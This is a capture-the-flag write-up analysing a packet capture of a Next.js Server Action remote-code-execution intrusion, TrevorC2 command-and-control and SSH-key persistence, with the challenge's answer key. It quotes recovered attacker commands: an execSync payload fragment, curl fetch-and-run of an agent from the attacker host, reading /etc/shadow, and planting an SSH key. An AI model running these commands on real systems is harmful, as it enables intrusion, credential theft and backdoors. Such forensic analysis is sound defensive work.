# Challenge Overview
This challenge is a network-forensics Q&A task based on one capture file: `network.pcap`.
The objective is to recover attacker behavior and answer 10 incident-response questions.

Recovered final answers:
- Q1: `192.168.56.104`
- Q2: `192.168.56.103`
- Q3: `nmap`
- Q4: `CVE-2025-55182`
- Q5: `echo 123`
- Q6: `TrevorC2`
- Q7: `aa34042ac9c17b459b93c0d49c7124ea`
- Q8: `/etc/passwd`
- Q9: `echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIP4L46b5SCsXlizakO+iXIr2pjQ48dryUiX1tCGbzEUZ kali@kali' > /home/daffainfo/.ssh/authorized_keys`
- Q10: `T1098.004`

# Initial Analysis
Primary triage was performed directly on the PCAP with `tshark` and small Python parsers.

Exact command used:
```bash
cd official_writeup_submission
./scripts/collect_evidence_q1_q6.sh network.pcap
```

What this established:
- Attacker to victim exploit traffic is `192.168.56.104 -> 192.168.56.103`.
- Large-scale SYN scan pattern exists from attacker to victim (`1000` unique destination ports, `1012` SYN packets), consistent with `nmap` behavior.
- First malicious Server Action exploit frame is `2419`.
- First executed command extracted from exploit payload is `echo 123`.
- Later C2 agent evidence includes `TrevorC2` (decoded from downloaded `a.py`).

Evidence output file:
- `proof/q1_q6_evidence.txt`

# Vulnerability Identification
The exploitation traffic against port `3000` uses a Next.js Server Action abuse pattern:
- Multipart POST body includes `__proto__` and `constructor:constructor` gadget structure.
- Payload executes `process.mainModule.require('child_process').execSync(...)`.
- Response flow abuses `NEXT_REDIRECT` via `x-action-redirect` semantics.

Exact extraction command used during analysis:
```bash
tshark -r network.pcap \
  -Y 'http.request.method=="POST" && tcp.dstport==3000' \
  -T fields -e frame.number -e http.file_data
```

Decoded payload evidence from frame `2419` contains:
```text
..."_prefix":"var res=process.mainModule.require('child_process').execSync('echo 123').toString().trim();..."
```

Why this maps to Q4:
- The attack chain and payload structure match the known vulnerable Next.js Server Action RCE pattern used in this challenge context.
- The solved challenge answer for exploited vulnerability is `CVE-2025-55182`.

# Exploitation
## 1) RCE validation and staging
Attacker command sequence extracted from malicious POST payloads:
- `echo 123`
- `whoami`
- `hostname`
- `curl https://192.168.56.104:4433 -k`
- `curl https://192.168.56.104:4433/t/agents/a.py -o a.py -k`
- `python3 a.py &`

This proves remote code execution and agent deployment on victim `192.168.56.103`.

## 2) TLS C2 retrieval and agent deobfuscation
The victim retrieves agent code over TLS:
- Request frame: `2702` (`GET /t/agents/a.py`)
- Response frame: `2705` (`text/x-python`, obfuscated loader)

The chat workflow decrypted TLS and extracted the agent payload. The reproducible solver script then replays that process with PCAP-derived RSA/PMS keylog material.

Exact confirmation command:
```bash
python3 scripts/solve_q7_q10.py --pcap network.pcap --json proof/q7_q10.json
```

The decoded agent contains:
```python
CIPHER = ("aa34042ac9c17b459b93c0d49c7124ea")
```

This is Q7.

## 3) TrevorC2 channel decryption and attacker tasking
After extracting `CIPHER`, encrypted TrevorC2 traffic was decrypted:
- Beacon registration from victim (`/images?guid=...`) decrypts to `magic_hostname=server1`.
- Server tasking is embedded in HTML comment `oldcss=...`.
- Victim command output is exfiltrated via `GET /images?guid=...`.

Decrypted command timeline (see `proof/q7_q10.txt` and `proof/q7_q10.json`):
- Frame `2859`: `server1::::cat /etc/passwd`
- Frame `2861`: output begins with passwd content
- Frame `2888`: `server1::::cat /etc/shadow`
- Frame `3210`: `server1::::echo 'ssh-ed25519 ... kali@kali' > /home/daffainfo/.ssh/authorized_keys`
- Frame `3299`: `server1::::mkdir /home/daffainfo/.ssh`
- Frame `3324`: repeat write to `authorized_keys`
- Frame `3379`: `server1::::cat /home/daffainfo/.ssh/authorized_keys`

How Q8, Q9, Q10 were derived:
- Q8 first file accessed by attacker command: `/etc/passwd` (from first decrypted file-touching command in tasking stream).
- Q9 persistence method: SSH authorized key insertion into `/home/daffainfo/.ssh/authorized_keys`.
- Q10 MITRE ATT&CK mapping: `T1098.004` (Account Manipulation: SSH Authorized Keys).

# Files Used
- `network.pcap`
- Purpose: challenge packet capture.
- Execution: input to all `tshark` and Python analysis commands.

- `scripts/collect_evidence_q1_q6.sh`
- Purpose: reproducible extraction of evidence for Q1 to Q6.
- Execution: `./scripts/collect_evidence_q1_q6.sh network.pcap`

- `scripts/solve_q7_q10.py`
- Purpose: full reproducible decoder for Q7 to Q10 from PCAP only.
- Execution: `python3 scripts/solve_q7_q10.py --pcap network.pcap --json proof/q7_q10.json`

- `scripts/submit_answers.py`
- Purpose: optional helper to submit all 10 answers to remote service.
- Execution: `python3 scripts/submit_answers.py --host challenges.1pc.tf --port 42108`

- `scripts/solve_all_q1_q10.py`
- Purpose: single-command output of Q1 to Q10 using the exact in-chat analysis logic.
- Execution: `python3 scripts/solve_all_q1_q10.py --pcap network.pcap`

- `requirements.txt`
- Purpose: Python dependency pinning.
- Execution: `pip install -r requirements.txt`

- `proof/q1_q6_evidence.txt`
- Purpose: saved evidence output for Q1 to Q6.
- Generated by: `collect_evidence_q1_q6.sh`.

- `proof/q7_q10.txt`
- Purpose: saved solver stdout with final answers and decrypted persistence timeline.
- Generated by: `solve_q7_q10.py`.

- `proof/q7_q10.json`
- Purpose: machine-readable decrypted timeline and solved values.
- Generated by: `solve_q7_q10.py`.

- `proof/remote_submission.txt`
- Purpose: remote submission attempt log.
- Generated by: `submit_answers.py`.

- `proof/q1_q10_answers.txt`
- Purpose: one-shot generated final answer set for all questions.
- Generated by: `solve_all_q1_q10.py`.

# How to Reproduce
Dependencies:
- `tshark`
- `python3`
- `pip`
- Python package: `pycryptodome`

Exact steps:
```bash
cd official_writeup_submission
python3 -m venv .venv
source .venv/bin/activate
pip install -r requirements.txt

./scripts/collect_evidence_q1_q6.sh network.pcap | tee proof/q1_q6_evidence.txt
python3 scripts/solve_q7_q10.py --pcap network.pcap --json proof/q7_q10.json | tee proof/q7_q10.txt
python3 scripts/solve_all_q1_q10.py --pcap network.pcap | tee proof/q1_q10_answers.txt
```

Optional remote validation of all answers:
```bash
python3 scripts/submit_answers.py --host challenges.1pc.tf --port 42108 | tee proof/remote_submission.txt
```

Offsets:
- No memory corruption exploit was used.
- No stack/heap offset calculation was required in this solve.

# Flag
No flag string was recovered in this chat transcript.

Re-validation attempt against remote service returned `ConnectionRefusedError` at writeup time.
See `proof/remote_submission.txt`.

# Proof of Exploit
Concrete exploit proof artifacts:
- Malicious Next.js Server Action RCE payload in frame `2419` with `execSync('echo 123')`.
- Victim fetches attacker-hosted agent over TLS (`2702` request, `2705` response).
- Deobfuscated agent contains hardcoded C2 key `aa34042ac9c17b459b93c0d49c7124ea`.
- Decrypted TrevorC2 tasking shows first file access `cat /etc/passwd`.
- Decrypted tasking shows persistence by writing SSH key to `/home/daffainfo/.ssh/authorized_keys`.
- Decrypted verification command confirms persistence artifact content.

# AI Usage Disclosure
Did you use AI? → Yes  
Model → ChatGPT GPT-4o  
Subscription → ChatGPT Plus  
Prompts Used → PCAP-only forensic extraction, TLS decryption workflow guidance, payload decoding, timeline reconstruction, MITRE mapping, and writeup structuring prompts  
Verification → Every answer was validated against packet/frame-level evidence, decrypted payload output, and replay scripts; an earlier incorrect guess for Q7 was corrected after full TLS + agent decode validation  

# Lessons Learned
- PCAP-only challenges can hide decisive evidence inside encrypted channels, so transport-layer decryption can be mandatory.
- Obfuscated droppers can be peeled deterministically by repeating their own decode primitive until a stable script appears.
- Persistence detection is strongest when command-and-output pairs are reconstructed as a chronological C2 timeline.
- MITRE mapping should be done on the exact persistence action, not the broader tool family.
